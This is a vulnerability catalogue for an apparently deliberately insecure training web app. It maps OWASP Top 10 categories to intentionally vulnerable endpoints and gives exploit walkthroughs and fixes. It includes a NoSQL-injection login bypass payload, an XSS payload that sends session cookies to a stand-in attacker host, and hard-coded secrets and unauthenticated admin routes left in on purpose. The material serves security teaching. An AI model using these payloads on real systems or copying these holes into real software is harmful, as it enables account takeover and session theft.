# Vulnerability Catalogue

Each entry maps an **OWASP Top 10** category to the **vulnerable** code in
`backend/routes/vulnerable.js` and an exploitation walkthrough.

---

## 1. Injection — NoSQL Injection in Login

**Endpoint:** `POST /api/vuln/login`

**Vulnerable code:**
```js
const user = await User.findOne({ email, password });
```

The body is passed directly to Mongo. An attacker can send operators:

```json
{ "email": { "$ne": null }, "password": { "$ne": null } }
```

This matches the first user in the collection and returns a valid JWT.

**Impact:** Auth bypass, account takeover, data exposure.
**Fix:** see `MITIGATIONS.md` §1.

---

## 2. Cross-Site Scripting (XSS)

### Stored XSS — `POST /api/vuln/comments`
Body is saved raw and rendered with `dangerouslySetInnerHTML` on the
frontend. Payload:

```html
<img src=x onerror="fetch('http://attacker/?c='+document.cookie)">
```

### Reflected XSS — `GET /api/vuln/search?q=<script>alert(1)</script>`
The query string is concatenated into an HTML response without encoding.

**Impact:** session hijack, defacement, phishing.
**Fix:** see `MITIGATIONS.md` §2.

---

## 3. Broken Authentication

`POST /api/vuln/login` signs JWTs with a hard-coded secret `"secret123"`,
no expiry, and no rate limit. An attacker can:
- forge tokens once the secret is guessed/leaked,
- brute force credentials at unlimited rate.

**Fix:** strong env-loaded secret, `expiresIn`, rate limiting, account
lockout, MFA.

---

## 4. Security Misconfiguration

- No `helmet()` -> missing CSP / HSTS / X-Frame-Options.
- `cors({ origin: '*' })` on `/api/vuln`.
- Verbose error handler returns full stack traces.
- `.env` example committed with real-looking secrets.

**Fix:** Helmet on all responses, strict CORS allowlist, sanitized error
handler, never commit secrets.

---

## 5. Insecure Direct Object References (IDOR)

`GET /api/vuln/users/:id` returns ANY user document if you know the id.
There is no check that `req.user.id === req.params.id`.

```bash
curl http://localhost:5000/api/vuln/users/<other-user-id>
```

**Fix:** authenticate, then verify ownership or admin role; project out
sensitive fields.

---

## 6. Broken Access Control

`GET /api/vuln/admin/users` and `DELETE /api/vuln/admin/users/:id` are
exposed with no auth — full admin takeover.

**Fix:** `requireAuth` + `requireRole('admin')` middleware.

---

## 7. Sensitive Data Exposure

`POST /api/vuln/login` returns the full Mongoose document including the
password hash and `ssn`. `GET /api/vuln/users/:id` does the same.

**Fix:** projection (`.select('-password -ssn')`) and explicit DTOs.

---

## 8. Weak Password Policy

`POST /api/vuln/register` accepts ANY password (e.g. `"1"`) and lets the
client set `role: "admin"` (mass assignment).

**Fix:** server-side complexity rules, never trust client-supplied role.
